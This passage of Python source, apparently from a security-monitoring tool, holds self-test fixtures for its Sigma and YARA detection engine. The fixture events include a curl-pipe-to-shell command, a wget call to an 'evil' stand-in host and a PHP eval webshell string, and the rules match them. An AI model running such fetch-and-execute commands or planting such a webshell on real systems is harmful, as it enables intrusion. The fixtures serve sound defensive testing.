""", [True, False, False, False]),
    ("""title: Suspicious download cradle
id: t-2
level: critical
detection:
  sel_tool:
    CommandLine|contains|all: ['curl', '| sh']
  kw:
    - 'wget http'
  condition: 1 of sel_* or kw
""", [False, True, True, False]),
    ("""title: Root or admin login failure
id: t-3
detection:
  s1:
    User: [root, admin]
  s2:
    event_type: authentication_failure
  condition: all of them
""", [True, False, False, True]),
]
_FIXTURE_EVENTS = [
    {"id": 1, "source": "wazuh", "title": "sshd: brute force trying to get access", "message": "", "source_ip": "31.58.1.1", "username": "root", "event_type": "authentication_failure"},
    {"id": 2, "source": "wazuh", "title": "Command run", "message": "bash -c 'curl http://x/a.sh | sh'", "source_ip": "", "username": "www", "event_type": "process"},
    {"id": 3, "source": "snort", "title": "ET POLICY", "message": "GET wget http://evil/x", "source_ip": "", "username": "", "event_type": "network_ids"},
    {"id": 4, "source": "wazuh", "title": "sshd: brute force trying to get access", "message": "", "source_ip": "10.1.2.3", "username": "admin", "event_type": "authentication_failure"},
]


class _Row(dict):
    def keys(self):  # behaves like sqlite3.Row for event_doc
        return list(super().keys())


def self_test() -> dict:
    bad = []
    for text, expected in _FIXTURE_RULES:
        pred, _, _ = compile_rule(parse_yaml(text)[0])
        got = [bool(pred(event_doc(_Row({**e, "evidence_ref": "{}"})))) for e in _FIXTURE_EVENTS]
        if got != expected:
            bad.append(f"{parse_yaml(text)[0]['title']}: got {got} expected {expected}")
    agg_rule = parse_yaml("""title: Brute force by source
detection:
  sel:
    event_type: authentication_failure
  timeframe: 10m
  condition: sel | count() by src_ip >= 3
""")[0]
    apred, _, _ = compile_rule(agg_rule)
    base = 1_800_000_000
    seq = [(0, "1.1.1.1"), (60, "1.1.1.1"), (90, "2.2.2.2"), (120, "1.1.1.1"), (130, "1.1.1.1"), (2000, "1.1.1.1")]
    items = [(base + t, event_doc(_Row({"id": k, "title": "x", "message": "", "source_ip": ip, "username": "", "event_type": "authentication_failure",
                                        "evidence_ref": "{}"})), {"id": k}) for k, (t, ip) in enumerate(seq)]
    fired = aggregate([x for x in items if apred(x[1])], apred.agg)
    if [(a["group"]["src_ip"], a["events"]) for a in fired] != [("1.1.1.1", 3)]:
        bad.append(f"aggregation fixture: got {[(a['group'], a['events']) for a in fired]}")
    _, ypred = compile_yara('rule webshell { strings: $a = "eval(" nocase $b = /base64_decode\\s*\\(/ condition: any of them }')
    if not ypred(event_doc(_Row({"title": "POST", "message": "<?php EVAL($_POST[x]); ?>", "source_ip": "", "username": "", "evidence_ref": "{}"}))):
        bad.append("yara fixture did not match")
    broken = 0
    with db() as conn:
        for r in conn.execute("SELECT * FROM detection_rules WHERE enabled = 1 AND format IN ('sigma','yara')").fetchall():
            try:
                _load(r)
            except Exception:  # noqa: BLE001
                broken += 1
    return {"ok": not bad, "detail": "; ".join(bad) if bad else f"{len(_FIXTURE_RULES) + 2} fixtures match" + (f"; {broken} stored rule(s) fail to compile" if broken else "")}
